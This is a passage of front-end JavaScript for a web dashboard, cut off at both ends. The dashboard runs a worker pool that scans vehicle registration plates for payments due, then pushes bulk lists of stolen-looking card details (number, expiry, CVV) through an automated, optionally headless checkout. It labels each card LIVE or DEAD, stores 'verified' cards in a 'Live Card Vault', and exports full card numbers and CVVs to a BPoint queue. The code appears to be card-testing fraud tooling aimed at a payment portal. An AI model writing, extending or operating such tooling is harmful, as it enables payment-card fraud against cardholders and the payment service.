                        const tr = document.createElement('tr');
                        tr.innerHTML = `<td style="font-weight:600;color:var(--text-muted);">W${i}</td><td class="code">${w.plate} ${checkedStr}</td><td>${sh}</td><td>${sh.includes('HIT') ? '✅' : sh === 'Error' ? '❌' : isRunning ? '⚡' : '…'}</td>`;
                        regoWorkersBody.appendChild(tr);
                    }
                }
            }

            // Live Hits Feed
            if (d.recent_hits && d.recent_hits.length > 0 && regoHitsBody) {
                regoHitsBody.innerHTML = '';
                [...d.recent_hits].reverse().forEach(hit => {
                    const tr = document.createElement('tr');
                    const parts = hit.split(',');
                    let displayStr = hit;
                    if (parts.length >= 2) {
                        const platePart = parts[1];
                        let timeStr = '—';
                        try {
                            const dateObj = new Date(parts[0].replace(' ', 'T'));
                            if (!isNaN(dateObj.getTime())) {
                                timeStr = dateObj.toLocaleTimeString();
                            }
                        } catch (e) {}
                        displayStr = `<div style="display:flex; justify-content:space-between; align-items:center; width:100%;">
                            <div>
                                <span style="color:#2ecc71;font-weight:bold;font-size:0.9rem;">🟢 ${platePart}</span>
                                <span style="color:var(--text-muted);font-size:0.75rem;margin-left:6px;">(${timeStr})</span>
                            </div>
                            <button type="button" class="btn btn-secondary btn-hit-to-checkout" data-plate="${escAttr(platePart)}" style="padding:2px 8px; font-size:0.72rem;">💳 Checkout</button>
                        </div>`;
                    }
                    tr.innerHTML = `<td style="color:var(--text-primary);font-size:0.82rem;padding:8px 12px;">${displayStr}</td>`;
                    regoHitsBody.appendChild(tr);
                });
                regoHitsBody.querySelectorAll('.btn-hit-to-checkout').forEach(btn => {
                    btn.addEventListener('click', (e) => {
                        const p = e.currentTarget.getAttribute('data-plate');
                        if (p) {
                            navigateTo('mod-checkout');
                            const cin = document.getElementById('checkout-plates-input');
                            if (cin) cin.value = p;
                            showToast(`Loaded plate ${p} into checkout`, '💳', 2000);
                        }
                    });
                });
            } else if (regoHitsBody) {
                regoHitsBody.innerHTML = '<tr><td class="table-empty">No hits yet.</td></tr>';
            }

            // Recent Inspections Feed
            if (regoActivityBody) {
                const activity = d.recent_activity || [];
                if (regoTabBadgeActivity) regoTabBadgeActivity.textContent = String(activity.length);
                if (activity.length === 0) {
                    regoActivityBody.innerHTML = '<tr><td colspan="6" class="table-empty">No inspection activity recorded yet.</td></tr>';
                } else {
                    regoActivityBody.innerHTML = '';
                    [...activity].reverse().forEach(act => {
                        const tr = document.createElement('tr');
                        let badge = '<span class="badge" style="opacity:0.8;">⚪ Active</span>';
                        if (act.result === 'hit') {
                            badge = '<span class="badge badge-live" style="font-weight:700;">🟢 Payment Due</span>';
                        } else if (act.result === 'not_found') {
                            badge = '<span class="badge" style="opacity:0.6;">✖ Not Found</span>';
                        } else if (act.result === 'error') {
                            badge = '<span class="badge badge-error">⚠️ Error</span>';
                        } else if (act.result === 'skipped') {
                            badge = '<span class="badge" style="opacity:0.7;">⚪ Skipped</span>';
                        }

                        const actionBtn = act.result === 'hit' 
                            ? `<button type="button" class="btn btn-secondary btn-quick-checkout" data-plate="${escAttr(act.plate)}" style="padding:2px 8px; font-size:0.7rem;">💳 Checkout</button>`
                            : `<span style="color:var(--text-muted); font-size:0.75rem;">—</span>`;

                        tr.innerHTML = `
                            <td class="text-muted" style="font-size:0.78rem;">${act.timestamp || '—'}</td>
                            <td><span style="color:var(--cyan); font-weight:700; font-size:0.78rem;">W${act.worker}</span></td>
                            <td class="code" style="font-weight:700; color:var(--text-primary);">${act.plate}</td>
                            <td>${badge}</td>
                            <td class="text-secondary" style="font-size:0.78rem;">${act.message || '—'}</td>
                            <td style="text-align:right;">${actionBtn}</td>
                        `;
                        regoActivityBody.appendChild(tr);
                    });
                    regoActivityBody.querySelectorAll('.btn-quick-checkout').forEach(btn => {
                        btn.addEventListener('click', (e) => {
                            const p = e.currentTarget.getAttribute('data-plate');
                            if (p) {
                                navigateTo('mod-checkout');
                                const cin = document.getElementById('checkout-plates-input');
                                if (cin) cin.value = p;
                                showToast(`Loaded plate ${p} into checkout`, '💳', 2000);
                            }
                        });
                    });
                }
            }

            // Update plate vault from central store (count always; full table when expanded)
            try {
                if (typeof refreshPlateVault === 'function') {
                    await refreshPlateVault(false);
                } else if (regoQueueCount) {
                    const qRes = await fetch('/api/checkout/queue');
                    const qData = await qRes.json();
                    regoQueueCount.textContent = String(qData.queue?.length || 0);
                }
            } catch {}
        } catch (e) { console.error('Rego poll error', e); }
    }

    if (btnRegoStart) {
        btnRegoStart.addEventListener('click', async () => {
            hapticHeavy();
            const startPlate = document.getElementById('rego-start-plate')?.value.trim() || '';
            const numWorkers = parseInt(document.getElementById('rego-workers-amount')?.value, 10) || 10;
            try {
                const res = await fetch('/api/rego/start', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ start_plate: startPlate || null, num_workers: numWorkers }) });
                if (!res.ok) { const e = await res.json(); showToast('Error: ' + (e.error || 'Start failed'), '❌'); return; }
                if (!regoPoll) regoPoll = setInterval(pollRego, 1500);
                pollRego();
                fetchRegoLogs();
                showToast('Worker pool started', '🚀', 2500);
            } catch (e) { console.error(e); }
        });
    }

    if (btnRegoStop) {
        btnRegoStop.addEventListener('click', async () => {
            haptic();
            const res = await fetch('/api/rego/stop', { method: 'POST' });
            if (res.ok) {
                setTimeout(() => {
                    if (regoPoll) { clearInterval(regoPoll); regoPoll = null; }
                    pollRego();
                }, 800);
                showToast('Worker pool stopped', '🛑', 2500);
            }
        });
    }

    // ── Plate Vault (central plate_store) ──
    const regoPlateCounts = document.getElementById('rego-plate-counts');
    const plateAddInput = document.getElementById('plate-add-input');
    const btnPlatesAdd = document.getElementById('btn-plates-add');
    const btnPlatesOrganise = document.getElementById('btn-plates-organise');

    const regoStartPlateInput = document.getElementById('rego-start-plate');
    if (regoStartPlateInput) {
        regoStartPlateInput.addEventListener('paste', (e) => {
            const pasted = (e.clipboardData || window.clipboardData)?.getData('text') || '';
            const plates = extractPlatesFromText(pasted);
            if (plates.length > 0) {
                e.preventDefault();
                regoStartPlateInput.value = plates[0];
                showToast(`Extracted plate ${plates[0]}`, '🚗', 1500);
            }
        });
    }

    if (plateAddInput) {
        plateAddInput.addEventListener('paste', (e) => {
            const pasted = (e.clipboardData || window.clipboardData)?.getData('text') || '';
            const plates = extractPlatesFromText(pasted);
            if (plates.length > 0) {
                e.preventDefault();
                plateAddInput.value = plates.join(' ');
                showToast(`Extracted ${plates.length} plate(s)`, '🚗', 2000);
            }
        });
    }

    function plateStatusBadge(status) {
        const s = String(status || 'queued').toLowerCase();
        if (s === 'queued' || s === 'processing') return `<span class="badge badge-running">${s}</span>`;
        if (s === 'success') return `<span class="badge badge-live">live</span>`;
        if (s === 'no_payment') return `<span class="badge" style="opacity:0.8;">no pay</span>`;
        if (s === 'failed') return `<span class="badge badge-error">failed</span>`;
        if (s === 'removed') return `<span class="badge" style="opacity:0.6;">removed</span>`;
        return `<span class="badge">${s}</span>`;
    }

    async function refreshPlateVault(forceShow) {
        try {
            const res = await fetch('/api/plates?in_queue=1&limit=300');
            const d = await res.json();
            const queue = d.queue || [];
            const plates = d.plates || [];
            const counts = d.counts || {};
            if (regoQueueCount) regoQueueCount.textContent = String(queue.length);
            if (regoPlateCounts) {
                const bits = [];
                if (counts.success) bits.push(`live ${counts.success}`);
                if (counts.failed) bits.push(`fail ${counts.failed}`);
                if (counts.no_payment) bits.push(`no-pay ${counts.no_payment}`);
                if (counts.removed) bits.push(`rm ${counts.removed}`);
                regoPlateCounts.textContent = bits.length ? `· ${bits.join(' · ')}` : '';
            }
            if (forceShow && regoQueueContainer) {
                regoQueueContainer.style.display = 'block';
                regoQueueVisible = true;
            }
            if (regoQueueTableBody) {
                if (plates.length === 0) {
                    regoQueueTableBody.innerHTML = '<tr><td colspan="5" class="table-empty">Queue empty.</td></tr>';
                } else {
                    regoQueueTableBody.innerHTML = plates.map(p => {
                        const plate = p.plate || p;
                        const status = p.status || 'queued';
                        const source = p.source || '—';
                        const attempts = p.attempts != null ? p.attempts : '—';
                        return `<tr data-plate="${escAttr(plate)}">
                            <td class="code" style="color:#2ecc71;font-weight:bold;">${plate}</td>
                            <td>${plateStatusBadge(status)}</td>
                            <td class="text-muted" style="font-size:0.75rem;">${source}</td>
                            <td class="text-muted" style="font-size:0.75rem;">${attempts}</td>
                            <td style="text-align:right;">
                                <button type="button" class="btn-plate-remove" data-plate="${escAttr(plate)}"
                                    style="background:rgba(255,94,98,0.12);border:1px solid rgba(255,94,98,0.25);border-radius:6px;padding:2px 8px;font-size:0.7rem;cursor:pointer;color:var(--rose);"
                                    title="Remove from queue">✕</button>
                            </td>
                        </tr>`;
                    }).join('');
                    regoQueueTableBody.querySelectorAll('.btn-plate-remove').forEach(btn => {
                        btn.addEventListener('click', async (e) => {
                            const plate = e.currentTarget.getAttribute('data-plate');
                            if (!plate) return;
                            try {
                                haptic();
                                const r = await fetch('/api/plates/remove', {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify({ plate })
                                });
                                const data = await r.json();
                                if (data.success) {
                                    showToast(`Removed ${plate}`, '🗑️', 1500);
                                    refreshPlateVault(true);
                                } else showToast(data.error || 'Remove failed', '❌');
                            } catch { showToast('Remove failed', '❌'); }
                        });
                    });
                }
            }
        } catch (e) {
            console.error('refreshPlateVault', e);
        }
    }

    if (btnRegoViewQueue) {
        btnRegoViewQueue.addEventListener('click', async () => {
            haptic();
            regoQueueVisible = !regoQueueVisible;
            if (regoQueueContainer) {
                regoQueueContainer.style.display = regoQueueVisible ? 'block' : 'none';
            }
            if (regoQueueVisible) await refreshPlateVault(true);
        });
    }

    if (btnPlatesAdd) {
        btnPlatesAdd.addEventListener('click', async () => {
            haptic();
            const raw = plateAddInput?.value || '';
            if (!raw.trim()) { showToast('Enter one or more plates', '⚠️'); return; }
            try {
                const res = await fetch('/api/plates', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ plates: raw, source: 'manual' })
                });
                const data = await res.json();
                if (data.success) {
                    showToast(`Added ${data.added?.length || 0} · skipped ${data.skipped?.length || 0}`, '➕', 2500);
                    if (plateAddInput) plateAddInput.value = '';
                    await refreshPlateVault(true);
                } else showToast(data.error || 'Add failed', '❌');
            } catch { showToast('Add failed', '❌'); }
        });
    }

    if (btnPlatesOrganise) {
        btnPlatesOrganise.addEventListener('click', async () => {
            haptic();
            try {
                const res = await fetch('/api/plates/organise', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ sort: true, drop_failed: false, purge_removed: false })
                });
                const data = await res.json();
                if (data.success) {
                    showToast(
                        `Organised: ${data.queue_before} → ${data.queue_after} (dropped ${data.removed_from_queue?.length || 0})`,
                        '🧹',
                        3000
                    );
                    await refreshPlateVault(true);
                } else showToast(data.error || 'Organise failed', '❌');
            } catch { showToast('Organise failed', '❌'); }
        });
    }

    if (btnRegoSendCheckout) {
        btnRegoSendCheckout.addEventListener('click', async () => {
            haptic();
            try {
                // Prefer current organised queue; if empty, load from history via store filters
                let qRes = await fetch('/api/checkout/queue');
                let qData = await qRes.json();
                let plates = qData.queue || [];
                if (plates.length === 0) {
                    const loadRes = await fetch('/api/checkout/load-from-history', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({})
                    });
                    const loadData = await loadRes.json();
                    plates = loadData.queue || [];
                    showToast(`Loaded ${loadData.loaded || 0} plates from history`, '📋', 2500);
                }
                if (plates.length === 0) {
                    showToast('Plate vault is empty', '⚠️');
                    return;
                }
                navigateTo('mod-checkout');
                const checkoutInput = document.getElementById('checkout-plates-input');
                if (checkoutInput) checkoutInput.value = plates.join('\n');
                showToast(`Sent ${plates.length} plates to checkout`, '💳', 2500);
                await refreshPlateVault();
            } catch (e) {
                console.error('Send to checkout error', e);
                showToast('Failed to send plates to checkout', '❌');
            }
        });
    }

    if (btnRegoClearHits) {
        btnRegoClearHits.addEventListener('click', async () => {
            haptic();
            if (!confirm('Clear the live plate queue? Plate history (success/no-pay) is kept.')) return;
            try {
                const res = await fetch('/api/plates/clear', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ purge: false })
                });
                if (res.ok) {
                    showToast('Live queue cleared', '🗑️', 2000);
                    if (regoQueueCount) regoQueueCount.textContent = '0';
                    if (regoQueueTableBody) regoQueueTableBody.innerHTML = '<tr><td colspan="5" class="table-empty">Queue empty.</td></tr>';
                    await refreshPlateVault();
                    pollRego();
                } else {
                    showToast('Failed to clear vault', '❌');
                }
            } catch (e) {
                console.error('Clear hits error', e);
                showToast('Failed to clear vault', '❌');
            }
        });
    }

    // ── Checkout ──
    const btnCheckoutStart = document.getElementById('btn-checkout-start');
    const btnCheckoutStop = document.getElementById('btn-checkout-stop');
    const checkoutPlatesInput = document.getElementById('checkout-plates-input');
    if (checkoutPlatesInput) {
        checkoutPlatesInput.addEventListener('paste', (e) => {
            const pasted = (e.clipboardData || window.clipboardData)?.getData('text') || '';
            const plates = extractPlatesFromText(pasted);
            if (plates.length > 0) {
                e.preventDefault();
                const existing = extractPlatesFromText(checkoutPlatesInput.value);
                const combined = [...new Set([...existing, ...plates])];
                checkoutPlatesInput.value = combined.join('\n');
                showToast(`Extracted ${plates.length} plate(s) (total ${combined.length})`, '🚗', 2000);
            }
        });
    }
    const btnLoadFromHistory = document.getElementById('btn-load-from-history');
    const checkoutTermInput = document.getElementById('checkout-term-input');
    const checkoutResultsBody = document.getElementById('checkout-results-body');
    const checkoutLogsBody = document.getElementById('checkout-logs-body');
    const checkoutInterventionBox = document.getElementById('checkout-intervention-box');
    const checkoutPendingPlate = document.getElementById('checkout-pending-plate');
    const btnCheckoutSubmitCard = document.getElementById('btn-checkout-submit-card');
    let checkoutPoll = null;

    let lastCheckoutStatusKey = '';
    async function pollCheckout() {
        try {
            const res = await fetch('/api/checkout/status');
            const d = await res.json();
            if (d.is_running) {
                if (btnCheckoutStart) btnCheckoutStart.disabled = true;
                if (btnCheckoutStop) btnCheckoutStop.disabled = false;
                if (!checkoutPoll) checkoutPoll = setInterval(pollCheckout, 2500);
            } else {
                if (btnCheckoutStart) btnCheckoutStart.disabled = false;
                if (btnCheckoutStop) btnCheckoutStop.disabled = true;
                if (checkoutPoll) { clearInterval(checkoutPoll); checkoutPoll = null; }
                // Auto-refresh the plates textarea from the live queue when idle
                if (checkoutPlatesInput && d.remaining_plates != null) {
                    // Only auto-fill if textarea is empty AND queue has plates
                    // This prevents re-filling the same plates on every poll cycle
                    if (!checkoutPlatesInput.value.trim() && d.remaining_plates > 0) {
                        fetch('/api/checkout/queue').then(r => r.json()).then(q => {
                            if (q.queue && q.queue.length && !checkoutPlatesInput.value.trim()) {
                                checkoutPlatesInput.value = q.queue.join('\n');
                            }
                        }).catch(() => {});
                    }
                }
            }

            const statusKey = JSON.stringify({
                r: !!d.is_running,
                p: d.pending_payment?.plate || '',
                n: d.remaining_plates,
                logs: d.logs,
                results: d.results,
            });
            if (statusKey === lastCheckoutStatusKey) return;
            lastCheckoutStatusKey = statusKey;

            if (d.pending_payment?.plate) { checkoutInterventionBox?.classList.remove('hidden'); if (checkoutPendingPlate) checkoutPendingPlate.textContent = d.pending_payment.plate; }
            else { checkoutInterventionBox?.classList.add('hidden'); }

            if (d.logs?.length > 0 && checkoutLogsBody) {
                checkoutLogsBody.innerHTML = d.logs.map(line => {
                    const lower = line.toLowerCase();
                    let color = '';
                    let prefix = '';
                    
                    if (lower.includes('error') || lower.includes('fail') || lower.includes('exception') || lower.includes('cannot find') || lower.includes('✗')) {
                        color = '#ff5e62';
                        prefix = '🔴 ';
                    } else if (lower.includes('warning') || lower.includes('warn') || lower.includes('⚠')) {
                        color = '#f1c40f';
                        prefix = '🟡 ';
                    } else if (lower.includes('success') || lower.includes('found') || lower.includes('✓')) {
                        color = '#2ecc71';
                        prefix = '🟢 ';
                    } else if (lower.includes('info') || lower.includes('processing')) {
                        color = '#3498db';
                    }
                    
                    const safeLine = line.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
                    if (color) {
                        return `<span style="color: ${color};">${prefix}${safeLine}</span>`;
                    }
                    return safeLine;
                }).join('\n');
                checkoutLogsBody.scrollTop = checkoutLogsBody.scrollHeight;
            }

            // Checkout Results UI: live (SUCCESS) + fail only — no-pay skips stay in terminal logs only.
            const liveOrFailResults = (d.results || []).filter(r => {
                const s = String(r.status || '').toUpperCase().replace(/\s+/g, '_');
                return s === 'SUCCESS' || s === 'FAILED' || s === 'SUBMIT_NOT_CONFIRMED';
            });
            if (liveOrFailResults.length > 0 && checkoutResultsBody) {
                checkoutResultsBody.innerHTML = '';
                [...liveOrFailResults].reverse().forEach(r => {
                    const tr = document.createElement('tr');
                    const statusLower = (r.status || '').toLowerCase();
                    const badge = statusLower === 'success' ? '<span class="badge badge-live">LIVE</span>' :
                        `<span class="badge badge-error">${r.status || 'DEAD'}</span>`;
                    const last4 = r.card_last4 || (r.card_number && !String(r.card_number).startsWith('****') ? String(r.card_number).slice(-4) : (r.card_number ? String(r.card_number).replace(/\*/g, '') : ''));
                    const cardDisplay = last4 ? `****${last4}` : '—';
                    const outcome = r.outcome_reason || '—';
                    const screenshotLink = r.screenshot ? `<a href="/screenshots/wa_checkout/${r.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;display:inline-block;padding:0 5px;" title="View Screenshot">📸</a>` : '—';
                    const fullCard = hasFullCardDetails(r);
                    const retestBtn = buildCheckoutRetestButton(r);
                    const waBtn = fullCard
                        ? `<button type="button" onclick="fastLoadCard('wa', '${String(r.card_number).replace(/'/g, "\\'")}','${String(r.card_expiry||'').replace(/'/g, "\\'")}','${String(r.card_cvv||'').replace(/'/g, "\\'")}','${String(r.cardholder_name||'').replace(/'/g,"\\'")}','${String(r.plate||'').replace(/'/g, "\\'")}')" style="background:rgba(0,191,255,0.12); border:1px solid rgba(0,191,255,0.25); border-radius:6px; padding:3px 7px; font-size:0.7rem; cursor:pointer; color:var(--cyan);" title="Reload into WA Checkout">WA</button>`
                        : '';
                    const ppsrBtn = fullCard
                        ? `<button type="button" onclick="fastLoadCard('ppsr', '${String(r.card_number).replace(/'/g, "\\'")}','${String(r.card_expiry||'').replace(/'/g, "\\'")}','${String(r.card_cvv||'').replace(/'/g, "\\'")}','${String(r.cardholder_name||'').replace(/'/g,"\\'")}','${String(r.plate||'').replace(/'/g, "\\'")}')" style="background:rgba(255,94,98,0.12); border:1px solid rgba(255,94,98,0.25); border-radius:6px; padding:3px 7px; font-size:0.7rem; cursor:pointer; color:var(--rose);" title="Send to PPSR Check">PPSR</button>`
                        : '';
                    const actions = `<div style="display:flex; gap:4px; justify-content:center; flex-wrap:wrap;">
                        ${retestBtn}
                        ${waBtn}
                        ${ppsrBtn}
                    </div>`;
                    tr.innerHTML = `<td class="code">${r.plate || '—'}</td><td>${badge}</td><td class="code" style="font-size:0.75rem;">${cardDisplay}</td><td class="text-secondary" style="max-width:180px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap; font-size:0.78rem;" title="${escAttr(outcome)}">${outcome}</td><td style="text-align:center;">${screenshotLink}</td><td style="white-space:nowrap;">${actions}</td>`;
                    checkoutResultsBody.appendChild(tr);
                });
                bindCheckoutRetestButtons(checkoutResultsBody);
            } else if (checkoutResultsBody) { checkoutResultsBody.innerHTML = '<tr><td colspan="6" class="table-empty">No results yet.</td></tr>'; }

            // Auto-refresh vault and PPSR queue when checkout is running (cards being routed)
            if (d.is_running) {
                fetchVault();
                fetchPpsrQueue();
            }
        } catch (e) { console.error('Checkout poll', e); }
    }

    if (btnCheckoutStart) {
        btnCheckoutStart.addEventListener('click', async () => {
            hapticHeavy();
            let plates = checkoutPlatesInput?.value.trim() || '';
            const term = parseInt(checkoutTermInput?.value, 10) || 12;
            const headless = document.getElementById('checkout-headless-toggle')?.checked ?? true;

            // If no plates in the box, check if the live queue already has plates.
            // Only call load-from-history if the queue is empty — avoids re-filling with same plates.
            if (!plates) {
                try {
                    // First check the existing queue
                    const qRes = await fetch('/api/checkout/queue');
                    const qData = await qRes.json();
                    const existingQueue = qData.queue || [];

                    if (existingQueue.length > 0) {
                        // Queue already has plates — use them directly, don't re-load from history
                        plates = existingQueue.join('\n');
                        if (checkoutPlatesInput) checkoutPlatesInput.value = plates;
                        showToast(`Using ${existingQueue.length} plates from queue`, '📋', 1500);
                    } else {
                        // Queue is empty — load from history
                        showToast('Loading plates from history...', '📜', 1200);
                        const loadRes = await fetch('/api/checkout/load-from-history', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({})
                        });
                        const loadData = await loadRes.json();
                        if (loadData.queue && loadData.queue.length) {
                            checkoutPlatesInput.value = loadData.queue.join('\n');
                            plates = checkoutPlatesInput.value.trim();
                            showToast(`Loaded ${loadData.loaded || loadData.queue.length} new plates`, '📜', 1500);
                        } else {
                            showToast('No new Found plates in history', '⚠️');
                        }
                    }
                } catch (e) {
                    console.error(e);
                }
            }

            try {
                const res = await fetch('/api/checkout/start', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ plates, term, headless }) });
                const data = await res.json().catch(() => ({}));
                if (!res.ok || (data && data.success === false)) {
                    if (!checkoutPoll) checkoutPoll = setInterval(pollCheckout, 2500);
                    pollCheckout();
                    showToast((data && data.message) || 'Checkout already running', '⚠️');
                    return;
                }
                if (!checkoutPoll) checkoutPoll = setInterval(pollCheckout, 2500);
                pollCheckout();
                const msg = data.autoLoadedPlates ? 'Checkout started (auto-loaded plates)' : 'Checkout started';
                showToast(msg, '🚀', 2500);
            } catch (e) { console.error(e); }
        });
    }

    if (btnLoadFromHistory) {
        btnLoadFromHistory.addEventListener('click', async () => {
            haptic();
            try {
                const res = await fetch('/api/checkout/load-from-history', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({})
                });
                const data = await res.json();
                if (checkoutPlatesInput && Array.isArray(data.queue)) {
                    checkoutPlatesInput.value = data.queue.join('\n');
                }
                const loaded = data.loaded || 0;
                const total = data.total || 0;
                showToast(`Loaded ${loaded} from history (queue now has ${total})`, '📜');
            } catch (e) {
                console.error(e);
                showToast('Failed to load from history', '❌');
            }
        });
    }

    if (btnCheckoutStop) {
        btnCheckoutStop.addEventListener('click', async () => {
            haptic();
            await fetch('/api/checkout/stop', { method: 'POST' });
            setTimeout(pollCheckout, 800);
            showToast('Checkout stopping…', '🛑', 2500);
        });
    }

    // Single Card Manual Intervention Fields & Auto-Extraction
    const nameEl = document.getElementById('checkout-card-name');
    const numEl = document.getElementById('checkout-card-num');
    const mmEl = document.getElementById('checkout-card-mm');
    const yyEl = document.getElementById('checkout-card-yy');
    const cvvEl = document.getElementById('checkout-card-cvv');

    function handleSingleCardPaste(e) {
        const text = (e.clipboardData || window.clipboardData)?.getData('text') || '';
        if (!text) return;
        const card = extractCardFromLine(text);
        if (card) {
            e.preventDefault();
            if (nameEl) nameEl.value = card.cardholder_name;
            if (numEl) numEl.value = formatCardNumber(card.card_number);
            if (mmEl) mmEl.value = card.expiry_month;
            if (yyEl) yyEl.value = card.expiry_year;
            if (cvvEl) cvvEl.value = card.cvv;
            showToast('Card extracted & fields populated', '💳', 2000);
            haptic();
        }
    }
    [nameEl, numEl, mmEl, yyEl, cvvEl].forEach(input => {
        if (input) input.addEventListener('paste', handleSingleCardPaste);
    });

    if (numEl) {
        numEl.addEventListener('input', () => {
            const raw = numEl.value.replace(/\D/g, '').slice(0, 19);
            const formatted = formatCardNumber(raw);
            if (numEl.value !== formatted && raw.length > 0) {
                numEl.value = formatted;
            }
        });
    }

    if (btnCheckoutSubmitCard) {
        btnCheckoutSubmitCard.addEventListener('click', async () => {
            haptic();
            const rawNum = numEl?.value || '';
            const cardData = {
                cardholder_name: nameEl?.value.trim() || 'Valued Customer',
                card_number: rawNum.replace(/\D/g, ''),
                expiry_month: mmEl?.value.trim() || '',
                expiry_year: yyEl?.value.trim() || '',
                cvv: cvvEl?.value.trim() || ''
            };
            try {
                const res = await fetch('/api/checkout/provide-card', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(cardData)
                });
                if (res.ok) {
                    if (nameEl) nameEl.value = '';
                    if (numEl) numEl.value = '';
                    if (mmEl) mmEl.value = '';
                    if (yyEl) yyEl.value = '';
                    if (cvvEl) cvvEl.value = '';
                    checkoutInterventionBox?.classList.add('hidden');
                    showToast('Card submitted', '💳', 2000);
                    setTimeout(pollCheckout, 300);
                } else {
                    showToast('Failed to submit card', '❌');
                }
            } catch (e) {
                console.error('Card submit error', e);
                showToast('Error submitting card', '❌');
            }
        });
    }

    // Load cards from textarea to queue
    const btnCheckoutLoadCards = document.getElementById('btn-checkout-load-cards');
    const checkoutCardsInput = document.getElementById('checkout-cards-input');
    const checkoutCardsQueueBody = document.getElementById('checkout-cards-queue-body');
    let checkoutCardQueue = [];

    if (checkoutCardsInput) {
        checkoutCardsInput.addEventListener('paste', () => {
            setTimeout(() => {
                const cards = extractCardsFromText(checkoutCardsInput.value);
                if (cards.length > 0) {
                    checkoutCardsInput.value = cards.map(c => `${c.cardholder_name}|${c.card_number}|${c.expiry_month}|${c.expiry_year}|${c.cvv}`).join('\n');
                    showToast(`Extracted ${cards.length} card(s)`, '💳', 2000);
                }
            }, 0);
        });
    }

    if (btnCheckoutLoadCards && checkoutCardsInput && checkoutCardsQueueBody) {
        btnCheckoutLoadCards.addEventListener('click', async () => {
            haptic();
            const text = checkoutCardsInput.value.trim();
            if (!text) { showToast('No cards to load', '⚠️'); return; }

            const cards = extractCardsFromText(text);
            if (cards.length === 0) { showToast('No valid cards found in lines', '⚠️'); return; }

            try {
                await fetch('/api/checkout/load-cards', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ cards }) });
                checkoutCardQueue = cards;
                renderCardQueue();
                showToast(`Loaded ${cards.length} cards`, '💳', 2000);
                checkoutCardsInput.value = '';
                // also refresh from server to stay in sync
                setTimeout(refreshCheckoutCardQueue, 200);
            } catch (e) { showToast('Failed to load cards', '❌'); }
        });
    }

    // Clear cards button
    const btnCheckoutClearCards = document.getElementById('btn-checkout-clear-cards');
    if (btnCheckoutClearCards) {
        btnCheckoutClearCards.addEventListener('click', async () => {
            haptic();
            try {
                await fetch('/api/checkout/clear-cards', { method: 'POST' });
                checkoutCardQueue = [];
                renderCardQueue();
                showToast('Cards cleared', '🗑️', 2000);
            } catch (e) {
                showToast('Failed to clear cards', '❌');
            }
        });
    }

    // Export live/dead checkout cards to CSV
    const btnCheckoutExportCards = document.getElementById('btn-checkout-export-cards');
    if (btnCheckoutExportCards) {
        btnCheckoutExportCards.addEventListener('click', () => {
            haptic();
            if (!confirm('Export checkout cards CSV with full PAN/CVV? This requires explicit confirmation.')) return;
            window.location.href = '/api/checkout/export-cards?confirm=1';
        });
    }

    function renderCardQueue() {
        if (!checkoutCardsQueueBody) return;
        if (checkoutCardQueue.length === 0) {
            checkoutCardsQueueBody.innerHTML = '<tr><td colspan="4" class="table-empty">No cards loaded.</td></tr>';
            return;
        }
        checkoutCardsQueueBody.innerHTML = '';
        checkoutCardQueue.forEach((card, i) => {
            const tr = document.createElement('tr');
            tr.id = `card-queue-row-${i}`;
            const qLast4 = card.card_last4 || String(card.card_number || '').replace(/\D/g, '').slice(-4) || '????';
            tr.innerHTML = `<td class="code" style="font-size:0.75rem;">${qLast4}</td><td class="code">${card.expiry_month}/${card.expiry_year}</td><td id="card-queue-status-${i}"><span class="badge">PENDING</span></td><td id="card-queue-details-${i}" class="text-muted">Queued</td>`;
            checkoutCardsQueueBody.appendChild(tr);
        });
    }

    async function refreshCheckoutCardQueue() {
        if (!checkoutCardsQueueBody) return;
        try {
            const res = await fetch('/api/checkout/card-queue');
            const d = await res.json();
            checkoutCardQueue = Array.isArray(d.cards) ? d.cards : [];
            renderCardQueue();
        } catch {}
    }

    // ── Live Card Vault ──
    const vaultTableBody = document.getElementById('vault-table-body');
    const vaultCountBadge = document.getElementById('vault-count-badge');
    const btnVaultExportBpoint = document.getElementById('btn-vault-export-bpoint');
    const btnVaultClear = document.getElementById('btn-vault-clear');

    async function fetchVault() {
        if (!vaultTableBody) return;
        try {
            const res = await fetch('/api/cards/vault');
            const d = await res.json();
            const cards = d.cards || [];
            if (vaultCountBadge) vaultCountBadge.textContent = cards.length;
            if (cards.length === 0) {
                vaultTableBody.innerHTML = '<tr><td colspan="4" class="table-empty">No live cards yet.</td></tr>';
                return;
            }
            vaultTableBody.innerHTML = '';
            [...cards].reverse().forEach(c => {
                const tr = document.createElement('tr');
                const last4 = c.card_last4 || (c.card_number || '').slice(-4);
                const expiry = `${c.expiry_month || ''}/${c.expiry_year || ''}`;
                const plate = c.source_plate || '—';
                let verified = '—';
                try { verified = c.verified_at ? new Date(c.verified_at).toLocaleString() : '—'; } catch {}
                tr.innerHTML = `<td class="code" style="font-size:0.8rem;">****${last4}</td><td class="code">${expiry}</td><td class="code" style="color:var(--emerald);">${plate}</td><td class="text-muted" style="font-size:0.72rem;">${verified}</td>`;
                vaultTableBody.appendChild(tr);
            });
        } catch (e) { console.error('Vault fetch error', e); }
    }

    if (btnVaultExportBpoint) {
        btnVaultExportBpoint.addEventListener('click', async () => {
            haptic();
            if (!confirm('Export vault cards (full PAN/CVV) to the BPoint queue file on the server?')) return;
            try {
                const res = await fetch('/api/cards/vault/export-bpoint?confirm=1', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ confirm: true }),
                });
                const d = await res.json();
                if (d.exported != null) {
                    showToast(`${d.exported} cards exported to BPoint queue`, '📤', 2500);
                } else {
